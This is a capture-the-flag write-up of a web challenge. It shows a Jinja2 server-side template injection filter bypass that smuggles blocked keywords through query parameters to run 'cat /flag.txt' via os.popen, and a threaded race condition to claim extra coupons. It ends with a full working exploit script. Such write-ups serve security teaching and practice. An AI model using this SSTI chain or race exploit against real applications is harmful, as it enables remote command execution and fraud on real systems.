# Race to the Flag - 196 points

**Category:** Web  
**Author:** 0x1_man

## Challenge Description
A webapp with Coupons and premium memberships!! 

```
lets get that VIP feeling
```

## Initial Recon
I probbed around and found the following endpoints in the webapp
- `GET /` - Home Page
- `POST /register` - Account creation
- `POST /claim-coupon` - Get a $1 coupon 
- `POST /buy` - Buy premium membership (We need $3)
- `GET /receipt` - View your receipt (exclusive)

While we could have just claimed coupons, doing so every 0.1 seconds would just take forever.

## Vulnerabilities

### 1. SSTI in Username
During registration, the username was stored and rendered using Jinja2 templating. Offcourse we test with `{{7*7}}` (We got 49!). But the app had a filter for these keywords :(
- `__class__`
- `__mro__`
- `__subclasses__`
- `__globals__`
- `__builtins__`
- `import`
- `os`
- `popen`

### 2. Race Condition in Coupon Claim
So on we go to the next one
The rate limit check had a **0.1 second window**: So sending multiple requests at the same time would claim multiple coupons before reaching the rate limit
## Failed Approaches
I tried these and they werent as useful
**Direct SSTI payload**
```python
payload = "{{ ''.__class__.__mro__[2].__subclasses__() }}"
```
**Result:** Remember the filters.

**Encoding tricks**
```python
payload = "{{ ''|attr('__class__') }}"
```
**Result:** The filter wasnt as gullible(it checked the final resolved string), so still blocked.

**Single-threaded race**
```python
for _ in range(15):
    requests.post(f"{URL}/claim-coupon")
```
**Result:** Only got $1. Sequential stuff is quite slow

## The Solution

### Step 1: Smuggle SSTI Keywords using query parameters
Since the filter only checked the **username**, blocked keywords could just be passed through `request.args`
These would be resolved at render time by jinja to `__globals__`
```python
# Instead of:
payload = "{{ ''.__class__.__mro__ }}"

# Use:
payload = "{{ ''|attr(request.args.x) }}"
# With query: ?x=__class__
```

The full payload:
```python
payload = "{{ (lipsum|attr(request.args.g))[request.args.b][request.args.i](request.args.o)|attr(request.args.p)(request.args.c)|attr(request.args.r)() }}"

# Query params:
# g=__globals__
# b=__builtins__
# i=__import__
# o=os
# p=popen
# c=cat /flag.txt
# r=read
```

### Lets Win the

I used Python's `threading.Barrier` for multiple concurrent requests. All of them hit the endpoint at the same time to get ~15 coupons before rate limits.

```python
barrier = threading.Barrier(15)

def claim():
    sess = requests.Session()
    sess.cookies.update(cookies)
    barrier.wait()  # Wait for all threads
    res = sess.post(f"{URL}/claim-coupon")

threads = [threading.Thread(target=claim) for _ in range(15)]
for t in threads: t.start()
for t in threads: t.join()
```
### Step 3: Full Exploit

```python
import requests
import threading
import re

URL = "https://race-to-the-flag.challs.wreckctf.com"

# SSTI payload with smuggled keywords
payload = "{{ (lipsum|attr(request.args.g))[request.args.b][request.args.i](request.args.o)|attr(request.args.p)(request.args.c)|attr(request.args.r)() }}"

print("[*] 1. Registering with SSTI payload...")
session = requests.Session()
reg_res = session.post(f"{URL}/register", data={"username": payload})
cookies = dict(session.cookies)

print("[*] 2. Racing to claim coupons...")
barrier = threading.Barrier(15)

def claim():
    sess = requests.Session()
    sess.cookies.update(cookies)
    barrier.wait()
    res = sess.post(f"{URL}/claim-coupon")

threads = [threading.Thread(target=claim) for _ in range(15)]
for t in threads: t.start()
for t in threads: t.join()

print("[*] 3. Buying premium membership...")
buy_res = session.post(f"{URL}/buy").json()
if not buy_res.get("success"):
    print("[-] Race failed, try again")
    exit()

secret = buy_res["secret"]
print(f"[+] Got secret: {secret}")

print("[*] 4. Triggering SSTI...")
params = {
    "secret": secret,
    "g": "__globals__",
    "b": "__builtins__",
    "i": "__import__",
    "o": "os",
    "p": "popen",
    "c": "cat /flag.txt",
    "r": "read"
}

receipt_res = session.get(f"{URL}/receipt", params=params)
flag = re.search(r'wreck\{.*?\}', receipt_res.text)
print(f"[++] Flag: {flag.group(0)}")
```

## The Flag

```
wreck{r4c3_c0nd1t10n_+_$$_1nj3ct10n = <3}
```
## Tools Used

- Python `requests` library
- `threading` module for concurrency
- Burp Suite (initial recon)
- Chrome DevTools (examining responses)
## Resources

- [Jinja2 SSTI Cheatsheet](https://pequalsnp-team.github.io/cheatsheet/ssti)
- [Python Threading Documentation](https://docs.python.org/3/library/threading.html)
- [OWASP Rate Limiting](https://owasp.org/www-community/controls/Rate_Limiting)
